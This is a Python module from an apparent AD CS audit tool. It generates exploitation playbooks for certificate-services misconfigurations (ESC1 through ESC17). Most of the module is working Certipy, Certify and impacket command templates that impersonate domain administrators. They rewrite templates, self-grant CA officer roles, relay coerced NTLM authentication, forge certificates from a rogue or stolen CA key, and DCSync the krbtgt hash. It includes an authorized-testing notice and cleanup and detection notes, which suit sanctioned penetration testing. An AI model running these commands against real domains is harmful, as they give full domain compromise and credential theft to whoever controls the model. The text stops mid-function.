"""
Test mode: per-finding exploitation playbooks for an authorized engagement.

This module is the offensive counterpart to the read-only audit. It never runs
anything: for each :class:`~adcs_audit.model.Finding` the auditor already produced,
it emits the exact operator command sequence that would reproduce/exploit that
specific path, with the finding's real parameters substituted (CA name/host,
template, target principal, domain SID, OID link, enforcement posture). Values that
depend on the account the operator controls are left as clearly-marked placeholders
(``<attacker-user>``, ``<attacker-password>`` …) and listed once at the top.

Every Certipy command here was validated against **Certipy 5.1.0**. Certify
(Windows/C#) equivalents follow SpecterOps' published syntax and are given only for
the paths where Certify is the standard Windows tool; they are flagged as
version-dependent because the tool itself was not run against a Certify binary.

The generator is a pure function of ``(Finding, AuditContext, run environment)`` so
it is deterministic and unit-testable with synthetic findings and no lab.
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field
from typing import Dict, List, Optional

from .model import AuditContext, Finding, Severity

# ---------------------------------------------------------------------------
# Notices and the placeholder glossary
# ---------------------------------------------------------------------------

AUTHORIZED_USE_NOTICE = (
    "AUTHORIZED TESTING ONLY. The commands below reproduce and exploit the findings "
    "above: they request certificates, rewrite directory attributes, and can grant "
    "domain-wide privileges. Run them only against systems you are explicitly "
    "authorized to test, within the scope and rules of engagement of a written "
    "agreement. adcs-audit itself stays read-only - it only PRINTS these commands and "
    "never executes an attack."
)

CERTIFY_NOTE = (
    "Certipy commands were validated against Certipy 5.1.0. Certify (Windows/C#) "
    "commands follow SpecterOps' published syntax and were NOT validated against a "
    "binary here; flag names differ between Certify versions (e.g. /altname, /sid) - "
    "verify them against your build."
)

# Documented placeholders. Only the ones that actually appear in a given plan are
# listed at the top of that plan; the full set is printed once in the test-mode header.
PLACEHOLDERS: Dict[str, str] = {
    "<attacker-user>": "the low-privileged account you control and enroll as (it holds Enroll on the template)",
    "<attacker-password>": "that account's password; swap -p for -hashes [lm]:nt or -k for Kerberos",
    "<victim-account>": "an account you can rewrite (GenericWrite over its userPrincipalName)",
    "<victim-password>": "the victim account's password (you enroll as the victim in the UPN variant)",
    "<target-sam>": "sAMAccountName of the privileged account to impersonate",
    "<netbios>": "the NetBIOS domain name (usually the first DNS label, upper-cased)",
    "<target-machine>": "a target machine account with no UPN, e.g. a DC (DC01$)",
    "<target-fqdn>": "the host name to impersonate on a server-auth cert (e.g. a WSUS server)",
    "<request-id>": "the request ID Certipy prints when the SubCA request is denied",
    "<ca-name>": "the issuing CA common name (e.g. CORP-CA)",
    "<ca-host>": "the CA host FQDN",
    "<dc-ip>": "the domain controller IP",
    "<dc-host>": "the domain controller FQDN",
    "<domain-sid>": "the domain SID (S-1-5-21-...)",
    "<template>": "the certificate template name",
    "<client-auth-template>": "any client-authentication template you can enroll",
    "<ess-template>": "an enrollee-supplies-subject template you can enroll (an ESC1 template)",
    "<no-security-extension-template>": "a template with NoSecurityExtension (an ESC9 template)",
    "<cert-subject>": "the subject that matches the weak altSecurityIdentities value",
    "<pfx-password>": "the password Certipy set on the saved PFX (printed on enrollment)",
    "<relayed>": "the output name of the certificate obtained from the relay",
}

_PLACEHOLDER_RE = re.compile(r"<[a-z][a-z0-9-]*>")

# ESC paths whose object_name is a CA (not a template).
_CA_FAMILY = {"ESC6", "ESC7", "ESC8", "ESC11", "ESC16"}


# ---------------------------------------------------------------------------
# Data model
# ---------------------------------------------------------------------------


@dataclass
class Command:
    """One command the operator runs, with a one-line note on what it does."""

    text: str
    note: str
    tool: str = "certipy"  # certipy | certify | impacket | pkinittools | manual

    def to_dict(self) -> Dict[str, str]:
        return {"tool": self.tool, "command": self.text, "note": self.note}


@dataclass
class ExploitPlan:
    """The exploitation playbook for a single finding.

    ``kind`` says what to expect on the audited posture:
      * ``live``        - exploitable now; expected to succeed.
      * ``conditional`` - needs a precondition not met here (weakened DC, unpatched
                          CA, ESC6 combination); expected to fail as graded.
      * ``manual``      - requires a non-tool step (a directed ACL write, CA-key access).
      * ``none``        - no attack to run (baseline/context, out-of-scope, or a
                          non-exploitable surface); the notes say why.
    """

    esc_id: str
    headline: str
    kind: str
    preconditions: List[str] = field(default_factory=list)
    commands: List[Command] = field(default_factory=list)
    certify: List[Command] = field(default_factory=list)
    notes: List[str] = field(default_factory=list)

    @property
    def placeholders(self) -> List[str]:
        """The placeholder tokens that actually remain in this plan, with their docs."""
        found = set()
        texts = (
            [c.text for c in self.commands]
            + [c.text for c in self.certify]
            + self.preconditions
        )
        for t in texts:
            found.update(_PLACEHOLDER_RE.findall(t))
        return sorted(p for p in found if p in PLACEHOLDERS)

    def to_dict(self) -> Dict[str, object]:
        return {
            "esc_id": self.esc_id,
            "headline": self.headline,
            "kind": self.kind,
            "preconditions": self.preconditions,
            "placeholders": {p: PLACEHOLDERS[p] for p in self.placeholders},
            "commands": [c.to_dict() for c in self.commands],
            "certify": [c.to_dict() for c in self.certify],
            "notes": self.notes,
        }


@dataclass
class PlanEnv:
    """Values the tool actually knows at run time, used to fill the playbooks."""

    dns_domain: str = "<domain>"
    domain_sid: Optional[str] = None
    dc_ip: str = "<dc-ip>"
    dc_host: Optional[str] = None
    ca_hosts: Dict[str, str] = field(default_factory=dict)  # CA name -> DNS host
    esc9_templates: List[str] = field(default_factory=list)

    @classmethod
    def build(
        cls,
        ctx: AuditContext,
        findings: List[Finding],
        dc_ip: Optional[str] = None,
        dc_host: Optional[str] = None,
    ) -> "PlanEnv":
        # CA name -> DNS host, harvested from the findings that carry it (ESC6/7/8/11/16).
        ca_hosts: Dict[str, str] = {}
        for f in findings:
            host = f.evidence.get("ca_dns")
            if host:
                ca_hosts[f.object_name] = host
        return cls(
            dns_domain=(ctx.domain or "").lower() or "<domain>",
            domain_sid=ctx.domain_sid,
            dc_ip=dc_ip or "<dc-ip>",
            dc_host=dc_host,
            ca_hosts=ca_hosts,
            esc9_templates=list(ctx.esc9_templates),
        )

    # -- substitution helpers ------------------------------------------------

    @property
    def admin_sid(self) -> str:
        """The built-in Administrator SID (RID 500) - the worked-example target."""
        return f"{self.domain_sid}-500" if self.domain_sid else "<domain-sid>-500"

    @property
    def admin_upn(self) -> str:
        return f"administrator@{self.dns_domain}"

    @property
    def dc_host_or_ph(self) -> str:
        return self.dc_host or "<dc-host>"

    def auth_ca(self, ca_name: str, ca_host: str) -> str:
        """Auth + CA target args for req/ca (they take -ca and -target)."""
        return (
            f"-u <attacker-user>@{self.dns_domain} -p '<attacker-password>' "
            f"-dc-ip {self.dc_ip} -target {ca_host} -ca {ca_name}"
        )

    def auth_ldap(self) -> str:
        """Auth args for the LDAP-only subcommands (template/account) - NO -ca."""
        return f"-u <attacker-user>@{self.dns_domain} -p '<attacker-password>' -dc-ip {self.dc_ip}"

    def ca_name_host(self, finding: Finding) -> tuple[str, str]:
        """Resolve the issuing CA name and host for a finding, filling what is known."""
        name = None
        cas = finding.evidence.get("issued_by_cas")
        if isinstance(cas, list) and cas:
            name = cas[0]
        elif finding.object_name in self.ca_hosts:
            name = finding.object_name
        elif len(self.ca_hosts) == 1:
            name = next(iter(self.ca_hosts))

        host = self.ca_hosts.get(name) if name else None
        if host is None:
            host = finding.evidence.get("ca_dns")
        if host is None and len(self.ca_hosts) == 1:
            host = next(iter(self.ca_hosts.values()))
        return (name or "<ca-name>"), (host or "<ca-host>")


# ---------------------------------------------------------------------------
# Small builders shared by several paths
# ---------------------------------------------------------------------------


def _enforcement_note(finding: Finding) -> Optional[str]:
    """A one-line honesty note when the grade was downgraded by enforcement."""
    if finding.enforcement_dependent and finding.severity <= Severity.LOW:
        return (
            f"Graded {finding.severity.label} on the audited posture: {finding.grading_note} "
            "The variant below is expected to FAIL here; it is included for a weakened-DC / "
            "combination scenario and belongs in the report as such."
        )
    return None


def _first(value, default: str) -> str:
    if isinstance(value, list) and value:
        return str(value[0])
    if isinstance(value, str) and value:
        return value
    return default


def _weak_subject(value: str) -> Optional[str]:
    m = re.search(r"<S>([^<]+)", value)
    if m:
        return m.group(1)
    m = re.search(r"<RFC822>([^<]+)", value)
    if m:
        return m.group(1)
    return None


# ---------------------------------------------------------------------------
# Per-ESC builders
# ---------------------------------------------------------------------------


def _esc1(f: Finding, env: PlanEnv) -> ExploitPlan:
    tmpl = f.object_name
    ca, host = env.ca_name_host(f)
    a = env.auth_ca(ca, host)
    return ExploitPlan(
        esc_id="ESC1",
        headline="Mint a logon certificate as the target (enrollee-supplied SAN)",
        kind="live",
        preconditions=["The template is enrollable by a principal you control and needs no approval (true in this finding)."],
        commands=[
            Command(
                f"certipy req {a} -template {tmpl} -upn {env.admin_upn} -sid {env.admin_sid} -out esc1",
                "Enroll from the ESS template, writing the target's UPN and SID into the SAN "
                "(the SAN SID URL is the strong locator the KDC honours under Full Enforcement).",
            ),
            Command(
                f"certipy auth -pfx esc1.pfx -dc-ip {env.dc_ip} -username administrator -domain {env.dns_domain}",
                "PKINIT with the issued certificate -> TGT and the target's NT hash.",
            ),
        ],
        certify=[
            Command(
                f"Certify.exe request /ca:{host}\\{ca} /template:{tmpl} /altname:{env.admin_upn} /sid:{env.admin_sid}",
                "Windows: request the ESC1 cert; convert the PEM to PFX, then Rubeus asktgt /ptt.",
                tool="certify",
            ),
        ],
        notes=[
            "Worked example impersonates the built-in Administrator (RID 500) - substitute your "
            "engagement's target principal and its SID. Not mitigated by strong binding; expected to succeed.",
        ],
    )


def _esc2(f: Finding, env: PlanEnv) -> ExploitPlan:
    tmpl = f.object_name
    ca, host = env.ca_name_host(f)
    a = env.auth_ca(ca, host)
    return ExploitPlan(
        esc_id="ESC2",
        headline="Use the Any-Purpose certificate as an enrollment agent (on-behalf-of)",
        kind="live",
        preconditions=["The Any-Purpose/empty-EKU template is enrollable and ungated (true in this finding)."],
        commands=[
            Command(f"certipy req {a} -template {tmpl} -out esc2",
                    "Enroll the Any-Purpose certificate (it doubles as an enrollment-agent certificate)."),
            Command(f"certipy req {a} -template User -pfx esc2.pfx -on-behalf-of '<netbios>\\<target-sam>' -out esc2-obo",
                    "Act as an agent: request a User logon cert on behalf of a privileged UPN holder."),
            Command(f"certipy auth -pfx esc2-obo.pfx -dc-ip {env.dc_ip} -username <target-sam> -domain {env.dns_domain}",
                    "PKINIT as the target -> TGT + hash."),
        ],
        certify=[
            Command(f"Certify.exe request /ca:{host}\\{ca} /template:{tmpl}",
                    "Windows: enroll the Any-Purpose cert.", tool="certify"),
            Command("Certify.exe request /ca:<ca-host>\\<ca-name> /template:User "
                    "/onbehalfof:<netbios>\\<target-sam> /enrollcert:esc2.pfx /enrollcertpw:<pfx-password>",
                    "Windows: request on behalf of the target with the agent cert.", tool="certify"),
        ],
        notes=[
            "Target a UPN-bearing account; the UPN-less built-in Administrator fails the on-behalf-of flow "
            "(no locator). You can also use the Any-Purpose cert directly for your own account.",
        ],
    )


def _esc3(f: Finding, env: PlanEnv) -> ExploitPlan:
    tmpl = f.object_name
    ca, host = env.ca_name_host(f)
    a = env.auth_ca(ca, host)
    return ExploitPlan(
        esc_id="ESC3",
        headline="Obtain an enrollment-agent cert, then enroll on behalf of a privileged user",
        kind="live",
        preconditions=["The agent template is enrollable and a client-auth target template allows on-behalf-of enrollment."],
        commands=[
            Command(f"certipy req {a} -template {tmpl} -out agent",
                    "Enroll the Certificate Request Agent certificate."),
            Command(f"certipy req {a} -template User -pfx agent.pfx -on-behalf-of '<netbios>\\<target-sam>' -out esc3",
                    "Request a User logon cert on behalf of the target (genuine SID extension; strong binding does not stop it)."),
            Command(f"certipy auth -pfx esc3.pfx -dc-ip {env.dc_ip} -username <target-sam> -domain {env.dns_domain}",
                    "PKINIT as the target -> TGT + hash."),
        ],
        certify=[
            Command(f"Certify.exe request /ca:{host}\\{ca} /template:{tmpl}",
                    "Windows: enroll the agent cert.", tool="certify"),
            Command("Certify.exe request /ca:<ca-host>\\<ca-name> /template:User "
                    "/onbehalfof:<netbios>\\<target-sam> /enrollcert:agent.pfx /enrollcertpw:<pfx-password>",
                    "Windows: request on behalf of the target.", tool="certify"),
        ],
        notes=[
            "Target a UPN-bearing privileged account - the UPN-less built-in Administrator fails (no locator). "
            "The destination is one of this audit's ESC2/3-TARGET templates.",
        ],
    )


def _esc4(f: Finding, env: PlanEnv) -> ExploitPlan:
    tmpl = f.object_name
    la = env.auth_ldap()
    ca, host = env.ca_name_host(f)
    a = env.auth_ca(ca, host)
    return ExploitPlan(
        esc_id="ESC4",
        headline="Rewrite the template into ESC1, exploit, then restore it",
        kind="live",
        preconditions=[f"You hold a dangerous write (WriteDacl/WriteOwner/GenericWrite/GenericAll or ownership) over {tmpl}."],
        commands=[
            Command(f"certipy template {la} -template {tmpl} -save-configuration {tmpl}-backup.json",
                    "Back up the current template configuration first (you WILL restore it)."),
            Command(f"certipy template {la} -template {tmpl} -write-default-configuration",
                    "Rewrite the template into a vulnerable ESC1 configuration using your write access."),
            Command(f"certipy req {a} -template {tmpl} -upn {env.admin_upn} -sid {env.admin_sid} -out esc4",
                    "Enroll as the target through the now-ESC1 template."),
            Command(f"certipy auth -pfx esc4.pfx -dc-ip {env.dc_ip} -username administrator -domain {env.dns_domain}",
                    "PKINIT as the target -> TGT + hash."),
            Command(f"certipy template {la} -template {tmpl} -write-configuration {tmpl}-backup.json",
                    "CLEANUP (do not skip): restore the original template configuration from the backup."),
        ],
        notes=[
            "certipy template prompts before writing; answer yes (or add -force). ALWAYS restore from the backup - "
            "a left-behind ESC1 template weakens the domain. Note: certipy template talks to LDAP, so it takes -dc-ip, not -ca.",
        ],
    )


def _esc5(f: Finding, env: PlanEnv) -> ExploitPlan:
    obj = f.object_name
    is_ntauth = "NTAuth" in obj
    cmds = [
        Command(f"# directed write with your access over {obj}: publish a rogue CA certificate into "
                "NTAuthCertificates (Set-ADObject / ldapmodify - there is no single tool for the write).",
                "The write itself is the exploit; no Certipy verb performs it.", tool="manual"),
    ]
    if is_ntauth:
        cmds += [
            Command(f"certipy forge -ca-pfx rogue-ca.pfx -upn {env.admin_upn} -sid {env.admin_sid} -out admin_forged",
                    "Forge any identity with your rogue CA, whose certificate you published into NTAuth."),
            Command(f"certipy auth -pfx admin_forged.pfx -dc-ip {env.dc_ip} -username administrator -domain {env.dns_domain}",
                    "PKINIT as the target -> full domain compromise."),
        ]
    notes = ["Detection, not a one-liner, is the point here: writes to configuration-partition PKI objects almost never happen."]
    if not is_ntauth:
        notes.append(
            f"This finding is on {obj}; the forge chain above applies once the write reaches NTAuthCertificates - "
            "otherwise leverage whatever the written object controls (AIA/CDP/OID/CA object)."
        )
    return ExploitPlan(
        esc_id="ESC5",
        headline="Abuse write access on a PKI object (rogue CA into NTAuth, then forge)",
        kind="manual",
        preconditions=[f"You hold a dangerous write (or non-admin ownership) over {obj}."],
        commands=cmds,
        notes=notes,
    )


def _esc6(f: Finding, env: PlanEnv) -> ExploitPlan:
    ca, host = env.ca_name_host(f)
    a = env.auth_ca(ca, host)
    no_ext = _first(env.esc9_templates, "<no-security-extension-template>")
    live = f.severity >= Severity.CRITICAL
    notes = []
    if live:
        notes.append("LIVE here: an ESC9 template or ESC16 is present on this CA, so the injected SAN SID URL has "
                     "no validator to contradict it even under Full Enforcement.")
    else:
        notes.append("ESC6 alone is mitigated under Full Enforcement (the genuine validator wins over the injected "
                     "SAN SID URL). It becomes live combined with a NoSecurityExtension template (ESC9) or ESC16. "
                     "Remove the flag regardless.")
    return ExploitPlan(
        esc_id="ESC6",
        headline="Inject the target SID as a request SAN against a no-validator template",
        kind="live" if live else "conditional",
        preconditions=["The CA accepts a SAN from the request (EDITF_ATTRIBUTESUBJECTALTNAME2 - this finding) "
                       "AND the issued cert carries no SID validator (an ESC9 template or ESC16)."],
        commands=[
            Command(f"certipy req {a} -template {no_ext} -upn {env.admin_upn} -sid {env.admin_sid} -out esc6",
                    "Request the no-security-extension template and inject the target SID as the SAN URL; "
                    "ESC6 lets the CA accept it, and with no validator the KDC honours it."),
            Command(f"certipy auth -pfx esc6.pfx -dc-ip {env.dc_ip} -username administrator -domain {env.dns_domain}",
                    "PKINIT as the target -> TGT + hash."),
        ],
        notes=notes,
    )


def _esc7(f: Finding, env: PlanEnv) -> ExploitPlan:
    ca, host = env.ca_name_host(f)
    a = env.auth_ca(ca, host)
    return ExploitPlan(
        esc_id="ESC7",
        headline="Walk the SubCA officer chain to issue a logon cert for the target",
        kind="live",
        preconditions=["You hold ManageCA (and/or ManageCertificates) on the CA (this finding)."],
        commands=[
            Command(f"certipy ca {a} -add-officer <attacker-user>",
                    "Self-grant the certificate-manager (officer) role using your ManageCA right."),
            Command(f"certipy ca {a} -enable-template SubCA",
                    "Enable the built-in SubCA template (no EKU restriction)."),
            Command(f"certipy req {a} -template SubCA -upn {env.admin_upn} -sid {env.admin_sid} -out esc7",
                    "Submit a SubCA request as the target; it is DENIED - note the printed request ID, answer yes to save the key."),
            Command(f"certipy ca {a} -issue-request <request-id>",
                    "Issue the pending request with your new officer role."),
            Command(f"certipy req {a} -retrieve <request-id> -out esc7",
                    "Retrieve the now-issued certificate (saves esc7.crt + esc7.key)."),
            Command("certipy cert -key esc7.key -cert esc7.crt -export -out esc7.pfx",
                    "Pair the saved private key with the issued certificate into a PFX."),
            Command(f"certipy auth -pfx esc7.pfx -dc-ip {env.dc_ip} -username administrator -domain {env.dns_domain}",
                    "PKINIT as the target -> TGT + hash."),
        ],
        notes=["Nothing is forged: the CA issues a genuine cert to the target SID via a role you were wrongly granted, "
               "so strong binding does not help. CLEANUP: have the CA admin restore the CA security descriptor."],
    )


def _esc8(f: Finding, env: PlanEnv) -> ExploitPlan:
    reachable = f.evidence.get("http_certsrv") == "enabled" or f.evidence.get("https_certsrv") == "enabled"
    ca, host = env.ca_name_host(f)
    if not reachable:
        return ExploitPlan(
            esc_id="ESC8",
            headline="No web-enrollment relay surface detected",
            kind="none",
            notes=["No /certsrv/ HTTP(S) endpoint responded, so there is nothing to relay to - nothing to run. "
                   "Re-check manually if web enrollment is expected behind another name or port."],
        )
    scheme = "http" if f.evidence.get("http_certsrv") == "enabled" else "https"
    return ExploitPlan(
        esc_id="ESC8",
        headline="Relay a coerced privileged account to web enrollment",
        kind="live",
        preconditions=["The /certsrv/ endpoint accepts NTLM without Extended Protection for Authentication (verify EPA)."],
        commands=[
            Command(f"certipy relay -target {scheme}://{host} -template DomainController",
                    "Stand up the relay to web enrollment; -template matches the victim (DomainController for a DC)."),
            Command("# coerce the target (e.g. a DC machine account) with PetitPotam / Coercer so it "
                    "authenticates to your relay.",
                    "Coercion drives the NTLM auth into the relay; the relay enrolls a cert for the coerced account.",
                    tool="manual"),
            Command(f"certipy auth -pfx <relayed>.pfx -dc-ip {env.dc_ip}",
                    "Authenticate with the relayed certificate (a relayed DC cert -> DCSync)."),
        ],
        notes=["Unaffected by strong binding: the relayed certificate is genuine to the real coerced account. "
               "EPA could not be confirmed by the read-only probe - a hardened site will refuse the relay."],
    )


def _esc9(f: Finding, env: PlanEnv) -> ExploitPlan:
    tmpl = f.object_name
    ca, host = env.ca_name_host(f)
    a = env.auth_ca(ca, host)
    la = env.auth_ldap()
    live = f.severity >= Severity.HIGH
    plan = ExploitPlan(
        esc_id="ESC9",
        headline="No-security-extension template: forge the mapping via UPN or ESC6",
        kind="live" if live else "conditional",
        preconditions=["UPN variant: GenericWrite over a victim account. ESC6 variant: EDITF_ATTRIBUTESUBJECTALTNAME2 set on the CA."],
        commands=[
            Command(f"certipy account {la} -user <victim-account> -upn {env.admin_upn} update",
                    "UPN variant: using your GenericWrite over the victim, set its UPN to the target's name."),
            Command(f"certipy req -u <victim-account>@{env.dns_domain} -p '<victim-password>' -dc-ip {env.dc_ip} "
                    f"-target {host} -ca {ca} -template {tmpl} -out esc9upn",
                    "Enroll the no-security-extension template as the victim (its UPN now points at the target)."),
            Command(f"certipy account {la} -user <victim-account> -upn <victim-account>@{env.dns_domain} update",
                    "Revert the victim's UPN."),
            Command(f"certipy auth -pfx esc9upn.pfx -dc-ip {env.dc_ip} -username administrator -domain {env.dns_domain}",
                    "PKINIT as the target - succeeds only on a DC in Compatibility/Disabled; refused under Full Enforcement."),
            Command(f"certipy req {a} -template {tmpl} -upn {env.admin_upn} -sid {env.admin_sid} -out esc9esc6",
                    "ESC6 variant (works under Full Enforcement IF the CA is also ESC6): inject the target SID as the "
                    "SAN URL; the suppressed security extension leaves no validator to contradict it."),
            Command(f"certipy auth -pfx esc9esc6.pfx -dc-ip {env.dc_ip} -username administrator -domain {env.dns_domain}",
                    "PKINIT as the target via the ESC6 combination."),
        ],
    )
    n = _enforcement_note(f)
    if n:
        plan.notes.append(n)
    plan.notes.append("The UPN variant leaves two userPrincipalName 5136 flips seconds apart - a very specific signal.")
    return plan


def _esc10(f: Finding, env: PlanEnv) -> ExploitPlan:
    la = env.auth_ldap()
    return ExploitPlan(
        esc_id="ESC10",
        headline="Forge a UPN and authenticate over Schannel (LDAPS) as the target",
        kind="live",
        preconditions=["CertificateMappingMethods has the 0x4 UPN bit set (this finding) and you have GenericWrite over a victim."],
        commands=[
            Command(f"certipy account {la} -user <victim-account> -upn '<target-machine>$@{env.dns_domain}' update",
                    "Set a victim's UPN to a target with none (e.g. the DC machine account DC01$)."),
            Command(f"certipy req -u <victim-account>@{env.dns_domain} -p '<victim-password>' -dc-ip {env.dc_ip} "
                    "-target <ca-host> -ca <ca-name> -template <client-auth-template> -out esc10",
                    "Enroll any client-auth template as the victim."),
            Command(f"certipy account {la} -user <victim-account> -upn <victim-account>@{env.dns_domain} update",
                    "Revert the victim's UPN."),
            Command(f"certipy auth -pfx esc10.pfx -dc-ip {env.dc_ip} -ldap-shell",
                    "Authenticate over LDAPS; Schannel maps by the forged UPN -> LDAP shell as the target."),
        ],
        notes=["Independent of the KDC enforcement value: it depends on the Schannel 0x4 bit. Fix: set CertificateMappingMethods = 0x18."],
    )


def _esc11(f: Finding, env: PlanEnv) -> ExploitPlan:
    ca, host = env.ca_name_host(f)
    return ExploitPlan(
        esc_id="ESC11",
        headline="Relay a coerced account to the CA RPC enrollment interface",
        kind="live",
        preconditions=["The CA does not enforce RPC packet privacy (IF_ENFORCEENCRYPTICERTREQUEST unset - this finding)."],
        commands=[
            Command(f"certipy relay -target rpc://{host} -ca {ca} -template DomainController",
                    "Stand up an RPC (ICPR) relay to the CA - no web service needed."),
            Command("# coerce a privileged account (PetitPotam / Coercer) to authenticate to the relay.",
                    "The relay enrolls a certificate for the coerced account.", tool="manual"),
            Command(f"certipy auth -pfx <relayed>.pfx -dc-ip {env.dc_ip}",
                    "Authenticate with the relayed certificate."),
        ],
        notes=["Unaffected by strong binding: the relayed certificate is genuine to the real coerced account."],
    )


def _esc12(f: Finding, env: PlanEnv) -> ExploitPlan:
    return ExploitPlan(
        esc_id="ESC12",
        headline="Golden certificate from CA key access (host/HSM - out of scope)",
        kind="manual",
        preconditions=["Local shell / CA private-key access on the CA host (e.g. a vulnerable YubiHSM) - not remotely reachable."],
        commands=[
            Command(f"certipy forge -ca-pfx <ca-name>.pfx -upn {env.admin_upn} -sid {env.admin_sid} -out admin_forged",
                    "Given the CA key by any means, forge a golden certificate for the target."),
            Command(f"certipy auth -pfx admin_forged.pfx -dc-ip {env.dc_ip} -username administrator -domain {env.dns_domain}",
                    "PKINIT as the target."),
        ],
        notes=["This is a host/HSM issue, not a directory misconfiguration; it presumes a foothold on the CA and is listed for completeness."],
    )


def _esc13(f: Finding, env: PlanEnv) -> ExploitPlan:
    group = f.evidence.get("linked_group") or "the linked group"
    tmpl = _first(f.evidence.get("enrollable_templates"), "<template>")
    ca, host = env.ca_name_host(f)
    a = env.auth_ca(ca, host)
    privileged = bool(f.evidence.get("linked_group_is_privileged"))
    if not privileged:
        return ExploitPlan(
            esc_id="ESC13",
            headline="Issuance-policy group link (linked group not privileged)",
            kind="none",
            notes=[f"The issuance policy links to {group}, which was not detected as privileged - enrolling grants no "
                   "escalation, so there is nothing to run. Review whether the group should be linked at all."],
        )
    reachable = f.severity >= Severity.CRITICAL
    plan = ExploitPlan(
        esc_id="ESC13",
        headline=f"Enroll, authenticate, inherit the privileged group '{group}'",
        kind="live" if reachable else "conditional",
        preconditions=[f"A client-auth template carrying this issuance policy is enrollable by you ({tmpl})."],
        commands=[
            Command(f"certipy req {a} -template {tmpl} -out esc13",
                    "Enroll the template carrying the linked issuance policy as yourself (honest own SID)."),
            Command(f"certipy auth -pfx esc13.pfx -dc-ip {env.dc_ip} -username <attacker-user> -domain {env.dns_domain}",
                    f"PKINIT; your TGT now carries the '{group}' SID as if you were a member."),
            Command("export KRB5CCNAME=<attacker-user>.ccache",
                    "Point Kerberos at the issued ticket cache."),
            Command(f"secretsdump.py -just-dc-user krbtgt '{env.dns_domain}/<attacker-user>@{env.dc_host_or_ph}' "
                    f"-dc-ip {env.dc_ip} -target-ip {env.dc_ip} -k -no-pass",
                    f"If '{group}' is privileged (e.g. a member of Administrators), DCSync - here pulling krbtgt.",
                    tool="impacket"),
        ],
        notes=["Unaffected by strong binding: it escalates your own, honestly-mapped identity. The certificate looks "
               "entirely normal, so the finding lives in the directory config (msDS-OIDToGroupLink), not the logon."],
    )
    if not reachable:
        plan.notes.insert(0, "Graded "
                          f"{f.severity.label}: no enrollable client-auth template was found carrying this policy. "
                          "Confirm enrollment rights on a template that includes the OID before relying on this.")
    return plan


def _esc14(f: Finding, env: PlanEnv) -> ExploitPlan:
    acc = f.object_name
    weak = f.evidence.get("weak_mappings")
    if not weak:  # strong-mapping review finding
        return ExploitPlan(
            esc_id="ESC14",
            headline="Strong explicit mapping (review, no attack)",
            kind="none",
            notes=[f"{acc} uses a strong altSecurityIdentities mapping, which survives Full Enforcement by design. "
                   "No attack to run - the residual risk is WHO can write altSecurityIdentities on this account; audit that ACL."],
        )
    subject = _weak_subject(weak[0]) or "<cert-subject>"
    plan = ExploitPlan(
        esc_id="ESC14",
        headline="Satisfy a weak explicit mapping with a matching certificate",
        kind="conditional",
        preconditions=[f"A weak altSecurityIdentities value on {acc}, and an ESS template you can enroll to mint a matching cert."],
        commands=[
            Command(f"certipy req -u <attacker-user>@{env.dns_domain} -p '<attacker-password>' -dc-ip {env.dc_ip} "
                    f"-target <ca-host> -ca <ca-name> -template <ess-template> -subject '{subject}' -out esc14",
                    f"Obtain a certificate whose subject matches the weak map on {acc} (use an ESC1 template this audit found)."),
            Command(f"python3 gettgtpkinit.py -cert-pfx esc14.pfx {env.dns_domain}/{acc} esc14.ccache",
                    "Certipy 5.1 refuses a SID-mismatched logon, so drive PKINIT with PKINITtools gettgtpkinit "
                    "(or Rubeus asktgt) which does not impose that client-side check.", tool="pkinittools"),
        ],
    )
    n = _enforcement_note(f)
    if n:
        plan.notes.append(n)
    plan.notes.append("On a Full-Enforcement DC the weak map is refused like a forged UPN. The live variant on a hardened "
                      "DC is WRITE access to altSecurityIdentities (write a STRONG map to a cert you already hold).")
    return plan


def _esc15(f: Finding, env: PlanEnv) -> ExploitPlan:
    tmpl = f.object_name
    ca, host = env.ca_name_host(f)
    a = env.auth_ca(ca, host)
    return ExploitPlan(
        esc_id="ESC15",
        headline="Inject an application policy into a schema v1 template (EKUwu)",
        kind="conditional",
        preconditions=["The CA is UNPATCHED (CVE-2024-49019, fixed Nov 2024) - not remotely readable, so verify the CA level."],
        commands=[
            Command(f"certipy req {a} -template {tmpl} -upn {env.admin_upn} -sid {env.admin_sid} "
                    "-application-policies 'Client Authentication' -out esc15",
                    "Request the v1 ESS template and inject the Client Authentication application policy."),
            Command(f"certipy auth -pfx esc15.pfx -dc-ip {env.dc_ip} -username administrator -domain {env.dns_domain}",
                    "PKINIT as the target - succeeds only on an unpatched CA; a patched CA strips the policy and this fails."),
        ],
        notes=["To pivot via ESC3 instead, inject '-application-policies \"Certificate Request Agent\"'. "
               "Patch-dependent: this tool reads only the template shape; expected to FAIL on a current CA."],
    )


def _esc16(f: Finding, env: PlanEnv) -> ExploitPlan:
    ca, host = env.ca_name_host(f)
    a = env.auth_ca(ca, host)
    live = f.severity >= Severity.CRITICAL
    plan = ExploitPlan(
        esc_id="ESC16",
        headline="CA-wide SID-extension suppression: inject the target SID on any template",
        kind="live" if live else "conditional",
        preconditions=["The SID extension OID is in DisableExtensionList (this finding). To beat Full Enforcement, "
                       "the CA must also be ESC6; otherwise it is the dead UPN variant."],
        commands=[
            Command(f"certipy req {a} -template <client-auth-template> -upn {env.admin_upn} -sid {env.admin_sid} -out esc16",
                    "Request any client-auth template; the CA adds no SID validator, so the injected SAN SID URL stands."),
            Command(f"certipy auth -pfx esc16.pfx -dc-ip {env.dc_ip} -username administrator -domain {env.dns_domain}",
                    "PKINIT as the target -> TGT + hash."),
        ],
    )
    n = _enforcement_note(f)
    if n:
        plan.notes.append(n)
    if not live:
        plan.notes.append("Needs ESC6 as well (or a weakened DC): without it the injected SAN SID URL is overridden and the logon maps back to you.")
    return plan


def _esc17(f: Finding, env: PlanEnv) -> ExploitPlan:
    tmpl = f.object_name
    ca, host = env.ca_name_host(f)
    a = env.auth_ca(ca, host)
    return ExploitPlan(
        esc_id="ESC17",
        headline="Mint a trusted server-authentication identity for an arbitrary host",
        kind="live",
        preconditions=["The server-auth ESS template is enrollable and ungated (this finding)."],
        commands=[
            Command(f"certipy req {a} -template {tmpl} -dns <target-fqdn> -out esc17",
                    "Request a Server Authentication cert with an arbitrary DNS SAN - a CA-signed identity for a host that is not yours."),
        ],
        notes=[f"Produces a trusted server identity, not a logon (no PKINIT step). Set <target-fqdn> to the host you want "
               f"to impersonate (e.g. wsus.{env.dns_domain}); impact comes from what clients do when they trust it."],
    )


def _esc23_target(f: Finding, env: PlanEnv) -> ExploitPlan:
    return ExploitPlan(
        esc_id=f.esc_id,
        headline="ESC2/ESC3 target template (not an attack by itself)",
        kind="none",
        notes=[f"{f.object_name} is the DESTINATION an ESC2/ESC3 enrollment agent requests against (see the ESC2/ESC3 "
